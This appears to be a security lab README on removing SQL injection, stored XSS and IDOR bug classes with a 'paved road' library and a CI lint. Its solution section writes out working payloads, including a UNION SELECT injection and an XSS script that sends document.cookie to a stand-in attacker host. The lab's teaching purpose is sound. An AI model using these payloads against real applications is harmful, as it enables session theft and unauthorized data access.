# Lab 26.A: Paved road (kill three bug classes with one library)

**Difficulty:** Intermediate · **Time:** 3–4 hours · **Ports:** 23001 (vulnerable), 23002 (patched)

## Goal

Feel the difference between **fixing bugs** and **removing bug classes**. You will:

1. Exploit SQL injection, stored XSS and IDOR in a small notes service built the way most services are
   built: raw SQL strings, string-formatted HTML, and authorization checks scattered through the handlers.
2. Build (or study) `saferoad`, a tiny paved-road library with a **typed query builder**, an
   **auto-escaping template helper** and a **centralized, deny-by-default authz decorator and router**.
3. Port the service onto it and watch all three exploits fail, **without the product code containing a
   single explicit security check** beyond one policy function.
4. Add a **guardrail** (an AST lint) that fails CI when someone leaves the road, because a paved road
   nobody is required to use is a suggestion.

```
   BEFORE: every engineer, every endpoint, every time         AFTER: the platform does it once
  ┌───────────────────────────────────────────────┐   ┌──────────────────────────────────────────┐
  │ handler ── f"SELECT ... '{q}'" ──► sqlite      │   │ handler ── select(NOTES).where(...) ──┐  │
  │ handler ── "<h1>{title}</h1>".format() ──► HTML│   │ handler ── NOTE_PAGE.render(...)  ──┐ │  │
  │ handler ── (forgot owner check) ──► data       │   │ @requires("read","note",loader) ──┐ │ │  │
  └───────────────────────────────────────────────┘   │                                   ▼ ▼ ▼  │
     security = sum of 1000 individual decisions       │  saferoad: params-only SQL, escaping,    │
                                                       │  deny-by-default authz, sec headers      │
                                                       └──────────────────────────────────────────┘
                                                          security = 1 reviewed library + 1 lint rule
```

## Setup

Python 3.10+ standard library only.

```bash
cd modules/26-security-architecture/labs/paved-road
python3 vulnerable/app.py 23001 &
(cd patched && python3 app.py 23002 &)
```

API (identical for both): `POST /login {"username","password"}` → `{"token"}`; `POST /notes {"title","body"}`;
`GET /search?q=`; `GET /notes/<id>` (HTML). Send `Authorization: Bearer <token>`. Users: `alice/alice-pw`
(owns note 1) and `bob/bob-pw` (owns note 2, which contains `FLAG{bob-private-note}`).

## Steps

1. **Recon as alice.** Log in, create a note, search. Read `vulnerable/app.py`. List every place where
   untrusted data meets an interpreter (SQL, HTML) and every place where an object is fetched by ID.
2. **SQLi.** Make `/search` return bob's note. Remember the query shape:
   `... WHERE owner_id = 1 AND title LIKE '%<q>%'`.
3. **Stored XSS.** Create a note whose title, when viewed, executes script.
4. **IDOR.** Read note 2 as alice.
5. Run `python3 exploit/exploit.py http://127.0.0.1:23001 all` and compare it with yours.
6. **Design the paved road before reading `patched/saferoad.py`.** Write down the API you'd want a product
   engineer to use. Requirements:
   - It must be *impossible* (not just discouraged) to pass a raw SQL string to the database layer.
   - Values must always be bound parameters. Identifiers must come from code, never from requests.
   - Templates escape by default. Opting out needs a distinct, greppable type.
   - A route cannot be registered without an explicit authorization decision.
   - Authorization rules live in one registry. Unknown (resource, action) pairs are denied.
7. **Implement or study `saferoad`** and port the app (`patched/app.py`). Keep the HTTP interface identical.
8. **Add the guardrail.** Read `guard/no_raw_sql.py` and run it against both directories.
9. Run `bash test.sh`. It must print `ALL CHECKS PASSED`.

## Hints

<details><summary>Hint 1: SQLi</summary>

Close the quote and the LIKE, then `UNION SELECT` three columns from `notes`, then comment out the
trailing `%'` with `--`. Both sides of a UNION need the same number of columns.
</details>

<details><summary>Hint 2: XSS check</summary>

You don't need a browser to prove stored XSS. If your `<script>` tag comes back byte-for-byte in a
`text/html` response, a browser will execute it. The patched version should return `&lt;script&gt;`.
</details>

<details><summary>Hint 3: making raw SQL impossible</summary>

Make the database wrapper accept only `Query` objects (`isinstance` check) and raise on `str`. Product code
never holds a connection. Then lint for anyone importing `sqlite3` directly.
</details>

<details><summary>Hint 4: forcing an authz decision</summary>

Have each authz decorator set an attribute on the function (`fn._authz = ...`). `Router.add` raises if
it's missing. The app then **crashes at startup** if a developer forgets, which is the cheapest place
to find a bug.
</details>

## Solution

**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

<details><summary>Exploits</summary>

```
SQLi : GET /search?q=zzz' UNION SELECT id, title, body FROM notes --
XSS  : POST /notes {"title":"<script>fetch('//attacker.invalid/?c='+document.cookie)</script>","body":"x"}
       GET /notes/<new id>  -> raw <script> in the HTML
IDOR : GET /notes/2 as alice -> FLAG{bob-private-note}
```
</details>

<details><summary>Paved road (patched/saferoad.py), core ideas</summary>

```python
NOTES = Table("notes", id=int, owner_id=int, title=str, body=str)       # schema in code
db.fetchall(select(NOTES, NOTES.c.id, NOTES.c.title)
            .where((NOTES.c.owner_id == ctx.user["id"]) & NOTES.c.title.contains(q)))
# -> ('SELECT "notes"."id", "notes"."title" FROM "notes" WHERE ("notes"."owner_id" = ?)
#      AND ("notes"."title" LIKE ? ESCAPE '\')', (1, '%zzz\' UNION ...%'))

NOTE_PAGE = HtmlTemplate("<h1>$title</h1>")     # every value html.escape()d unless Markup

@policy("note", "read")
def can_read_note(user, note): return note["owner_id"] == user["id"]

@router.route("GET", r"/notes/(?P<note_id>\d+)")
@requires("read", "note", loader=load_note)     # load + authorize BEFORE the handler
def show_note(ctx, note_id): ...                # ctx.resource is already authorized
```
</details>

## Why the patch works

- **SQLi:** user input can only reach SQLite as a bound parameter. The SQL grammar is fixed when
  `build()` runs, and parameters are data in the VDBE, never parsed as SQL. Column types are checked,
  and LIKE wildcards in values are escaped (otherwise `q=%` would match everything, a minor information leak).
- **XSS:** `HtmlTemplate` escapes `& < > " '`, so the payload becomes text nodes. `html_response()` only accepts
  `Markup`, so you can't accidentally send an unescaped string. CSP `default-src 'none'` is a second layer.
- **IDOR:** the object is loaded and checked by the decorator before the handler runs. A missing rule or
  a crashing rule denies, and a denial returns 404 like a missing object, so IDs can't be enumerated.
- **Regression-proofing:** the router refuses undecorated routes, and `guard/no_raw_sql.py` fails CI on
  dynamic SQL outside `saferoad.py` (f-strings, `+`/`%`, `.format`, `.join`, and variables extended with `+=`).
- **Odd input fails safely:** a POST body that isn't a JSON object (e.g. `[1,2]`) gets `400 bad request`
  before any handler runs.

**What it doesn't cover:** wrong policy logic (`return True`), escaping for other contexts (inside `<script>`,
`href="javascript:..."`, CSS: you need context-aware templating such as Go's `html/template` or a framework),
`Markup()` misuse, business-logic bugs, and code that opens its own `sqlite3` connection (extend the guard
to ban `import sqlite3` outside the library).

## Detection idea

Even with the road paved, detect people trying the old attacks (it's free threat intel) and detect
**drift**: (1) WAF or app-log alerts for `UNION SELECT`, `<script`, or 404 bursts on sequential `/notes/<id>`
from one session (IDOR enumeration). (2) A CI metric: *percentage of services on the paved road*, and
alerts when `no_raw_sql` exceptions (`# nosec`-style suppressions) are added. Suppressions are where the
next bug lives.

## Stretch goals

1. Add `update()` and `delete()` to the builder, with a mandatory `where()` (no accidental full-table deletes).
2. Add a `@policy("note","share")` rule using relationship-based access (ReBAC): owners can share with
   users, and shared users can read. Model it the way Zanzibar does (Module 09/22).
3. Write the guard as a Semgrep rule (Module 12) and compare false-positive rates.
4. Add contextual escaping: an `attr_url()` helper that only allows `http(s)` schemes.
5. Measure adoption: write a script that scans a "monorepo" of 5 toy services and reports the paved-road
   coverage percentage. That's the metric you'd present to leadership.
